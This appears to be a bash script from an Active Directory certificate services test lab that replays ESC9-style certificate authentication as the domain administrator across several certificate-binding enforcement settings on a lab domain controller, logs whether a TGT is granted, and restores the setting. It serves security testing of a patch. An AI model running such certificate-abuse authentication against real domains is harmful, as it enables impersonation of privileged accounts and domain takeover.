#!/usr/bin/env bash
# R3b block 4a, row 72 on 3932: replay the certificate-auth cells of item 72a
# with a retry on KDC connect errors (the first pass caught the KDC mid
# restart: "connection reset" at SCBE=0 and "connection refused" at SCBE=1).
# The certificates were issued in that pass and are reused; alice's UPN is back
# to alice@lab.local, so nothing is changed in AD here.
set -uo pipefail
BR="${BR:-patched-3932}"
. "$(dirname "$0")/../r3/lib.sh"
OUT="$BASE/evidence/03-attacks/esc6/block4a/72a-auth-replay-$BR"; mkdir -p "$OUT"; cd "$LAB"
guard_branch "$BR"
: > "$OUT/run.log"
lg() { log "$*" | tee -a "$OUT/run.log"; }

auth_retry() { local pfx="$1" label="$2" i out
  for i in 1 2 3 4; do
    auth_pfx "$pfx" "$label" -username administrator -domain lab.local
    out=$(kali "tail -6 $label.txt 2>/dev/null | tr '\n' ' '")
    printf '%s' "$out" | grep -qE 'Connection refused|Connection reset|Connection error|timed out' || return 0
    lg "  $label transient connect error, retry $i"; sleep 25
  done; return 0
}

lg "state: alice UPN"
gc "$DC01_NAME" 120000 -Command "(Get-ADUser alice -Properties userPrincipalName).UserPrincipalName" | tail -2 | tee -a "$OUT/run.log"
lg "KDC: $("$VBM" guestcontrol "$DC01_NAME" run --exe 'C:\Windows\System32\cmd.exe' --username "$ADMIN_USER" --password "$ADMIN_PASS" --wait-stdout --timeout 60000 -- /c sc query Kdc 2>&1 | tr -d '\r' | grep -a STATE | tail -1)"

for pair in "esc9swap:0" "esc9swap:1" "esc9swap:2" "esc9clear:0" "esc9clear:1" "esc9clear:2"; do
  cert="${pair%%:*}"; scbe="${pair##*:}"
  lg "auth $cert at SCBE=$scbe"
  set_dc "$scbe" '' "72ar-$cert-$scbe" | tail -2 | tee -a "$OUT/run.log"
  auth_retry "$cert.pfx" "72ar-$cert-$scbe"
  lg "  $(kali "grep -aE 'Got TGT|Object SID mismatch|Authentication failed|Connection|error' 72ar-$cert-$scbe.txt | head -2 | tr '\n' ' '")"
done

set_dc 2 0x18 72ar-restore | tail -2 | tee -a "$OUT/run.log"
pull_kali_dir "/tmp/r3/$BR" "$OUT/kali"
{
  echo "item72a auth replay, branch=$BR, date=$(date '+%d/%m/%Y %H:%M:%S')"
  for s in 0 1 2; do
    echo "--- flag intact (no extension) SCBE=$s ---"; grep -aE 'Got TGT|Object SID mismatch|Authentication failed|error' "$OUT/kali/72ar-esc9swap-$s.txt" 2>/dev/null | head -3
    echo "--- flag cleared (SID extension) SCBE=$s ---"; grep -aE 'Got TGT|Object SID mismatch|Authentication failed|error' "$OUT/kali/72ar-esc9clear-$s.txt" 2>/dev/null | head -3
  done
  echo "--- carriers ---"; cat "$OUT/kali/esc9swap-carrier.txt" "$OUT/kali/esc9clear-carrier.txt" 2>/dev/null
} > "$OUT/summary.txt"
cat "$OUT/summary.txt"
echo "RESULT: ITEM72A_REPLAY_DONE"
